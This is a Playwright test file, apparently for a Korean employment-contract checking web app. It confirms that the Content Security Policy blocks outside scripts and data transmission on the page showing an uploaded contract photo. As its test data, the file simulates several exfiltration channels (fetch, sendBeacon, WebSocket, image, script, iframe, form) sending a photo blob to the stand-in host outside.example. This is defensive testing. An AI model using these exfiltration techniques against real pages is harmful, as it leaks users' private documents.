import { expect, FILES, passMaskEditor, test, title, TITLE } from "./support";

// CSP(next.config.ts): 계약서 사진이 있는 화면에서 외부 스크립트와 외부 전송이 막히는지 본다.
// 반대로 우리 화면이 CSP에 걸리지 않는지는 모든 테스트에 붙는 guard(support.ts)가 본다.
test.use({ allowCspBlocks: true });

const OUTSIDE = "https://outside.example";

test("사진을 올린 화면에서 외부 스크립트, 외부 전송이 모두 막힌다", async ({ page, context }) => {
  // CSP가 없으면 바깥 요청이 여기까지 와서 성공한다. 실제 인터넷에는 나가지 않는다
  const reached: string[] = [];
  await context.route(`${OUTSIDE}/**`, (route) => {
    reached.push(new URL(route.request().url()).pathname);
    return route.fulfill({ status: 200, headers: { "access-control-allow-origin": "*" }, body: "" });
  });

  await page.goto("/check");
  await page.getByRole("button", { name: /^근로계약서 점검/ }).click();
  await page.getByRole("button", { name: "내 계약서 확인하기" }).click();
  await expect(title(page, TITLE.upload)).toBeVisible();
  await page.locator('input[type="file"]').setInputFiles(FILES.photo);
  await passMaskEditor(page);
  await expect(page.getByRole("img", { name: "계약서 1장" })).toBeVisible();

  const blocked = await page.evaluate(async (outside) => {
    const seen: string[] = [];
    document.addEventListener("securitypolicyviolation", (e) => seen.push(e.effectiveDirective));
    const photo = await new Promise<Blob>((resolve) => {
      const canvas = document.createElement("canvas");
      canvas.toBlob((b) => resolve(b!), "image/jpeg");
    });
    await fetch(`${outside}/fetch`, { method: "POST", body: photo }).catch(() => {});
    try {
      navigator.sendBeacon(`${outside}/beacon`, photo);
    } catch {}
    try {
      new WebSocket(`${outside.replace("https", "wss")}/socket`);
    } catch {}
    new Image().src = `${outside}/image?data=1`;
    document.head.append(Object.assign(document.createElement("script"), { src: `${outside}/script.js` }));
    document.body.append(Object.assign(document.createElement("iframe"), { src: `${outside}/frame` }));
    const form = Object.assign(document.createElement("form"), { method: "post", action: `${outside}/form` });
    document.body.append(form);
    form.submit();
    await new Promise((resolve) => setTimeout(resolve, 500));
    return seen;
  }, OUTSIDE);

  expect(reached, "바깥 서버까지 간 요청").toEqual([]);
  expect(blocked.filter((d) => d === "connect-src")).toHaveLength(3); // fetch, sendBeacon, WebSocket
  expect(blocked).toEqual(expect.arrayContaining(["img-src", "script-src-elem", "frame-src", "form-action"]));
  // 막힌 폼 이동을 Playwright가 끝나기를 기다려서, 화면 요소 대신 주소로 그대로 있는지 본다
  expect(new URL(page.url()).pathname).toBe("/check");
});
